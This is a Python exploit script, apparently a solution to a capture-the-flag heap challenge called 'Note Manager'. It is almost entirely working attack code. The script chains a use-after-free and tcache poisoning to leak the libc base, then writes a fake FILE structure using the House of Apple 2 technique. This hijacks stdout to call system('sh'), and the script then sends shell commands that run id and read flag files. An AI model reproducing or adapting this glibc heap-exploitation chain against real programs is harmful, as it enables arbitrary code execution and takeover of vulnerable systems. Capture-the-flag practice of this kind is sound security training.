#!/usr/bin/env python3
"""Note Manager -> UAF tcache poison -> stdout FILE hijack -> House of Apple 2 -> system(" sh")."""
import sys,struct
sys.path.insert(0,'.')
from raw import C
from exploit_lib import dump,u64,p64

SZ=1024
CH=0x410
STDOUT_OFF=0x2355c0
SYSTEM_OFF=0x5c4c0
WFILE_JUMPS=0x233228

def build_fake(fake_addr, base):
    f=bytearray(0x100)
    f[0x00:0x08]=b'  sh\x00\x00\x00\x00'
    f[0x20:0x28]=p64(0)                 # write_base
    f[0x28:0x30]=p64(1)                 # write_ptr
    f[0x88:0x90]=p64(fake_addr+0x10)    # _lock -> zeroed memory
    f[0xa0:0xa8]=p64(fake_addr-0x10)    # _wide_data
    f[0xc0:0xc8]=p64(0)                 # _mode
    f[0xd8:0xe0]=p64(base+WFILE_JUMPS-0x20)  # shifted vtable
    # wide_data at fake-0x10: write_base(+0x18)->0x08, buf_base(+0x30)->0x20
    f[0x08:0x10]=p64(0)
    f[0x20:0x28]=p64(0)
    # wide_vtable at +0xd0 -> fake_addr ; __doallocate at fake+0x68
    f[0xd0:0xd8]=p64(fake_addr)
    f[0x68:0x70]=p64(base+SYSTEM_OFF)
    return bytes(f)

def key_from(two):
    """m0=second mangled, m1=head mangled -> (hi_head, addr_second)"""
    m0,m1=two
    for d in range(m0-16,m0+17):
        a=m1^d
        if (a>>12)==m0 and a%16==0:
            return d,a
    # empirical fallback
    d=((m1^m0)+CH)>>12
    return d,(m1^d)

c=C()
# --- alloc 2 big chunks, free both ---
c.add(0,SZ,b'A'*SZ); c.add(1,SZ,b'B'*SZ)
c.delete(0); c.delete(1)
d0=dump(c.show(0)); d1=dump(c.show(1))
m0=u64(d0); key=u64(d0,8); m1=u64(d1)
hi1=m0
ch0=m1^m0
ch1=ch0+CH
print(f'[+] heap chunk0={ch0:#x} chunk1={ch1:#x} hi={hi1:#x}')

# --- poison to read stdout pointer at 0x404080 ---
c.edit(1,p64(hi1^0x404070)+p64(key))
assert c.add(2,SZ,b'Z'*SZ)
assert c.add(3,SZ,b'\x00'*8)
P=u64(dump(c.show(3)),16)
base=P-STDOUT_OFF
assert base%0x1000==0, hex(base)
print(f'[+] libc base={base:#x} system={base+SYSTEM_OFF:#x}')

# --- write fake FILE into chunk1 (note 2) ---
payload=build_fake(ch1,base).ljust(SZ,b'\x00')
c.edit(2,payload)
print('[+] fake FILE written at',hex(ch1))

# --- second poison -> stdout pointer ---
SZ2=32
c.add(4,SZ2,b'C'*SZ2); c.add(5,SZ2,b'D'*SZ2)
c.delete(4); c.delete(5)
e0=dump(c.show(4)); e1=dump(c.show(5))
n0=u64(e0); k2=u64(e0,8); n1=u64(e1)
hi2=n0
print(f'[+] phase2 hi={hi2:#x} n1={n1:#x} key={k2:#x}')
c.edit(5,p64(hi2^0x404080)+p64(k2))
assert c.add(6,SZ2,b'E'*SZ2)
r=c.add(7,SZ2,p64(ch1)+p64(0))
print('[+] stdout pointer overwritten:',repr(r[:40]) if r else 'CRASH')
c.s.settimeout(1.0)
try: out=c.s.recv(8192)
except: out=b''
print('[+] trigger:',repr(out[:300]))
c.send(b'echo PWNED_MARKER; id; cat flag.txt /flag /flag.txt 2>/dev/null\n')
try: out2=c.s.recv(8192)
except: out2=b''
print('[+] shell:',repr(out2[:500]))
